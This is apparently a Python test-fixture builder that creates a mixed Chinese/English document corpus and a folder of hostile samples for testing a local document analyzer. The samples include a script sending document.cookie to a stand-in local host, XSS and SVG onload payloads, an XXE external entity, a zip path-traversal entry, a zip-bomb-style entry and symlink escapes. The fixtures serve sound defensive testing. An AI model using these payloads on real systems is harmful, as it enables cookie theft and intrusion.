"""Builds a realistic mixed-language corpus and a malicious sample set.

Everything is created under a caller-owned temporary directory.  The builder
returns a manifest that tests use to assert on counts, labels and content
leakage without depending on the analyzer's own view of the tree.
"""

from __future__ import annotations

import os
import subprocess
from pathlib import Path
from typing import Any

from . import builders

__all__ = [
    "OUTSIDE_SENTINELS",
    "build_malicious_corpus",
    "build_real_corpus",
    "create_escape_links",
    "snapshot_tree",
]

OUTSIDE_SENTINELS = (
    "OUTSIDE_SECRET_CONTENT_MUST_NOT_BE_READ",
    "PWNED_BY_MALICIOUS_SAMPLE",
)

_CHINESE_TEXT = (
    "企业知识库文档抽样说明：本文件用于验收本地文档分析器。\n"
    "第一段介绍制度文件的归档范围，包括采购、财务、人力与研发流程。\n"
    "第二段说明知识检索场景：员工提问后，系统应在制度文档中定位条款并给出出处。\n"
    "第三段记录常见问题，例如报销时限、合同审批层级与设备领用流程。\n"
) * 4

_ENGLISH_MD = (
    "# Knowledge Base Operations\n\n"
    "This runbook explains how the internal knowledge base is curated.\n"
    "Each team owns a folder of policies, procedures and FAQs.\n\n"
    "## Retrieval notes\n\n"
    "Answers should cite the section that supports them. Stale versions are archived.\n\n"
    "```json\n{\"owner\": \"platform-team\", \"review_cycle_days\": 90}\n```\n"
) * 3

_HTML_PAGE = """<!DOCTYPE html>
<html lang="zh-CN"><head>
<meta charset="utf-8">
<title>知识库门户</title>
<style>.hidden { color: red; }</style>
<link rel="stylesheet" href="https://cdn.example.invalid/style.css">
<script>window.__pwned = "SCRIPT_TOKEN_MUST_NOT_APPEAR";</script>
</head>
<body>
<h1>知识库门户 Knowledge Portal</h1>
<p>欢迎使用内部知识库，这里汇总了常见制度与流程说明。</p>
<p>English paragraph: use the search box to find policy documents.</p>
<script src="https://cdn.example.invalid/app.js"></script>
<img src="https://cdn.example.invalid/tracker.png" alt="tracker">
<noscript>NOSCRIPT_TOKEN_MUST_NOT_APPEAR</noscript>
</body></html>
"""


def _write(path: Path, data: bytes) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)


def create_escape_links(corpus_root: Path, outside_dir: Path) -> dict[str, Any]:
    """Create a symlink and a junction that point outside the corpus.

    Returns a manifest describing what could be created.  On Windows a file
    symlink may require privileges; a directory junction usually does not.
    """
    links_dir = corpus_root / "links"
    links_dir.mkdir(parents=True, exist_ok=True)
    outside_file = outside_dir / "secret.txt"
    outside_file.write_text("OUTSIDE_SECRET_CONTENT_MUST_NOT_BE_READ", encoding="utf-8")
    outside_nested = outside_dir / "nested"
    outside_nested.mkdir(parents=True, exist_ok=True)
    (outside_nested / "hidden.txt").write_text(
        "OUTSIDE_SECRET_CONTENT_MUST_NOT_BE_READ nested", encoding="utf-8"
    )

    manifest: dict[str, Any] = {"symlink": False, "junction": False}
    file_link = links_dir / "escape_file.txt"
    try:
        os.symlink(outside_file, file_link)
        manifest["symlink"] = True
    except (OSError, NotImplementedError):
        pass
    dir_link = links_dir / "escape_dir"
    if os.name == "nt":
        try:
            result = subprocess.run(
                ["cmd", "/c", "mklink", "/J", str(dir_link), str(outside_nested)],
                capture_output=True,
                text=True,
            )
            manifest["junction"] = result.returncode == 0 and dir_link.exists()
        except OSError:
            manifest["junction"] = False
    else:
        try:
            os.symlink(outside_nested, dir_link, target_is_directory=True)
            manifest["junction"] = True
        except OSError:
            pass
    manifest["outside_file"] = str(outside_file)
    return manifest


def build_real_corpus(workdir: Path) -> dict[str, Any]:
    """Create the mixed-language corpus under ``workdir/corpus``.

    Returns a manifest with paths and expectations.  All file content is
    deterministic; no test depends on the analyzer's code.
    """
    corpus = workdir / "corpus"
    outside = workdir / "outside"
    corpus.mkdir(parents=True, exist_ok=True)
    outside.mkdir(parents=True, exist_ok=True)

    _write(corpus / "text" / "中文说明.txt", _CHINESE_TEXT.encode("utf-8"))
    _write(corpus / "text" / "english_notes.md", _ENGLISH_MD.encode("utf-8"))
    _write(
        corpus / "text" / "mixed_data.csv",
        (
            "编号,名称,description,owner\n"
            "1,采购申请,purchase request workflow,procurement\n"
            "2,报销单,expense reimbursement policy,finance\n"
            "3,设备领用,device checkout process,it-support\n"
        ).encode("utf-8"),
    )
    _write(corpus / "web" / "page.html", _HTML_PAGE.encode("utf-8"))
    _write(
        corpus / "pdf" / "text_layer.pdf",
        builders.build_pdf(
            [
                "Annual leave policy: employees receive fifteen days of paid leave.",
                "Expense policy: submit receipts within thirty days of purchase.",
                "Travel policy: book flights through the internal travel desk.",
            ]
        ),
    )
    _write(
        corpus / "pdf" / "scanned.pdf",
        builders.build_pdf([], image_pages=[1, 2]),
    )
    _write(
        corpus / "pdf" / "encrypted.pdf",
        builders.build_pdf(["Encrypted payload must never be counted."], encrypt=True),
    )
    _write(corpus / "pdf" / "corrupt.pdf", b"%PDF-1.4\nthis is not a valid pdf body\n")
    _write(
        corpus / "office" / "report.docx",
        builders.build_docx(
            ["季度运营报告 Quarterly Operations Report", "本报告汇总采购与财务数据。"],
            tables=[
                [["指标", "Metric", "数值"], ["采购申请", "purchase requests", "128"], ["报销单", "expense claims", "64"]],
                [["部门", "Owner", "负责人"], ["财务", "finance", "王芳"]],
            ],
            images=1,
        ),
    )
    _write(
        corpus / "office" / "macro.docm",
        builders.build_docx(["宏文档示例"], macro=True),
    )
    _write(
        corpus / "office" / "deck.pptx",
        builders.build_pptx(
            ["第%d页：季度业务回顾 Quarter %d review" % (index, index) for index in range(1, 23)]
        ),
    )
    _write(
        corpus / "office" / "book.xlsx",
        builders.build_xlsx(
            [
                [["部门", "预算 Budget"], ["财务", "120000"], ["研发", "=SUM(B2:B2)"]],
                [["月份", "支出"], ["一月", "9000"], ["二月", "=SUM(B2:B2)"]],
                [["项目", "状态"], ["知识库", "进行中"], ["检索", "已完成"]],
            ]
        ),
    )
    _write(corpus / "images" / "scan.png", builders.PNG_BYTES)
    _write(corpus / "edge" / "empty.txt", b"")
    _write(corpus / "edge" / "old.doc", builders.ole_header())
    _write(corpus / "edge" / "unknown.xyz", b"\x00\x01\x02\x03 random binary payload\xff\xfe")
    _write(
        corpus / "deep" / "level1" / "level2" / "deep.md",
        "# Deep folder\n\nA note stored three levels below the corpus root.\n".encode("utf-8"),
    )
    _write(corpus / "rules" / "Thumbs.db", b"cache file excluded by rule")
    _write(
        corpus / "oversize" / "big.txt",
        ("oversize line " * 4000).encode("utf-8"),
    )

    links = create_escape_links(corpus, outside)
    return {
        "workdir": workdir,
        "corpus": corpus,
        "outside": outside,
        "links": links,
        "expected_selected": {
            "text/中文说明.txt",
            "text/english_notes.md",
            "text/mixed_data.csv",
            "web/page.html",
            "pdf/text_layer.pdf",
            "pdf/scanned.pdf",
            "pdf/encrypted.pdf",
            "pdf/corrupt.pdf",
            "office/report.docx",
            "office/macro.docm",
            "office/deck.pptx",
            "office/book.xlsx",
            "images/scan.png",
            "edge/empty.txt",
            "edge/old.doc",
            "edge/unknown.xyz",
            "deep/level1/level2/deep.md",
            "oversize/big.txt",
        },
    }


def build_malicious_corpus(workdir: Path) -> dict[str, Any]:
    """Create hostile samples under ``workdir/malicious``."""
    root = workdir / "malicious"
    root.mkdir(parents=True, exist_ok=True)

    _write(
        root / "evil_script.html",
        (
            "<html><head><title>Evil</title>"
            "<script>fetch('http://127.0.0.1:9/steal?c='+document.cookie);"
            "window.__pwned='PWNED_BY_MALICIOUS_SAMPLE';</script>"
            "<style>body{background:url(http://127.0.0.1:9/x.png)}</style></head>"
            "<body><p>Visible safe paragraph.</p>"
            "<img src='http://127.0.0.1:9/track.png' onerror=\"window.__pwned='PWNED_BY_MALICIOUS_SAMPLE'\">"
            "<iframe src='http://127.0.0.1:9/frame'></iframe>"
            "<svg onload=\"window.__pwned='PWNED_BY_MALICIOUS_SAMPLE'\"></svg>"
            "</body></html>"
        ).encode("utf-8"),
    )
    _write(
        root / "evil_injection.txt",
        (
            "<script>alert('PWNED_BY_MALICIOUS_SAMPLE')</script>\n"
            "<img src=x onerror=alert(1)>\n"
            "文本中的 HTML 注入样例：<b onmouseover=alert(1)>粗体</b>\n"
        ).encode("utf-8"),
    )
    _write(root / "evil_inline_dtd.docx", builders.build_docx(document_xml=(
        '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "PWNED_BY_MALICIOUS_SAMPLE">]>'
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        '<w:body><w:p><w:r><w:t>&lol;</w:t></w:r></w:p></w:body></w:document>'
    )))
    _write(root / "evil_padded_dtd.docx", builders.build_docx(document_xml=(
        '<?xml version="1.0"?>' + (" " * 9000)
        + '<!DOCTYPE lolz [<!ENTITY lol "PWNED_BY_MALICIOUS_SAMPLE">]>'
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        '<w:body><w:p><w:r><w:t>&lol;</w:t></w:r></w:p></w:body></w:document>'
    )))
    _write(root / "evil_xxe.docx", builders.build_docx(document_xml=(
        '<?xml version="1.0"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:9/xxe">]>'
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        '<w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>'
    )))
    nested = "<w:p><w:r><w:t>deep</w:t></w:r></w:p>"
    depth = 200
    deep_xml = (
        '<?xml version="1.0"?>'
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        "<w:body>" + "<w:p>" * depth + "<w:r><w:t>deep</w:t></w:r>" + "</w:p>" * depth
        + "</w:body></w:document>"
    )
    _write(root / "evil_deep_xml.docx", builders.build_docx(document_xml=deep_xml))
    _write(root / "evil_traversal.docx", builders.build_docx(
        extra_entries={"../evil.txt": b"traversal sentinel"}
    ))
    _write(root / "evil_zipbomb.docx", builders.build_docx(
        extra_entries={"word/media/bomb.bin": b"\x00" * (2 * 1024 * 1024)}
    ))
    _write(root / "evil_macro.docm", builders.build_docx(["macro carrier"], macro=True))
    _write(
        root / "evil_relations.docx",
        builders.build_zip(
            {
                "[Content_Types].xml": b"<Types/>",
                "_rels/.rels": (
                    '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                    '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" '
                    'Target="http://127.0.0.1:9/external.png" TargetMode="External"/></Relationships>'
                ).encode("utf-8"),
                "word/document.xml": (
                    '<?xml version="1.0"?>'
                    '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
                    "<w:body><w:p><w:r><w:t>Relationships are never fetched.</w:t></w:r></w:p></w:body></w:document>"
                ).encode("utf-8"),
            }
        ),
    )
    _write(root / "evil_svg.svg", (
        "<svg xmlns='http://www.w3.org/2000/svg' onload=\"alert('PWNED_BY_MALICIOUS_SAMPLE')\">"
        "<script>alert('PWNED_BY_MALICIOUS_SAMPLE')</script><text>svg</text></svg>"
    ).encode("utf-8"))
    _write(root / "evil_nul.txt", b"safe text\x00<script>PWNED_BY_MALICIOUS_SAMPLE</script>")
    return {"root": root}


def snapshot_tree(root: Path) -> dict[str, tuple[bytes, int]]:
    """Return ``{relative posix path: (bytes, mtime_ns)}`` for regular files."""
    result: dict[str, tuple[bytes, int]] = {}
    for dirpath, dirnames, filenames in os.walk(root, followlinks=False):
        dirnames.sort()
        for name in sorted(filenames):
            path = Path(dirpath) / name
            if path.is_symlink() or not path.is_file():
                continue
            stat = path.stat()
            result[path.relative_to(root).as_posix()] = (path.read_bytes(), stat.st_mtime_ns)
    return result
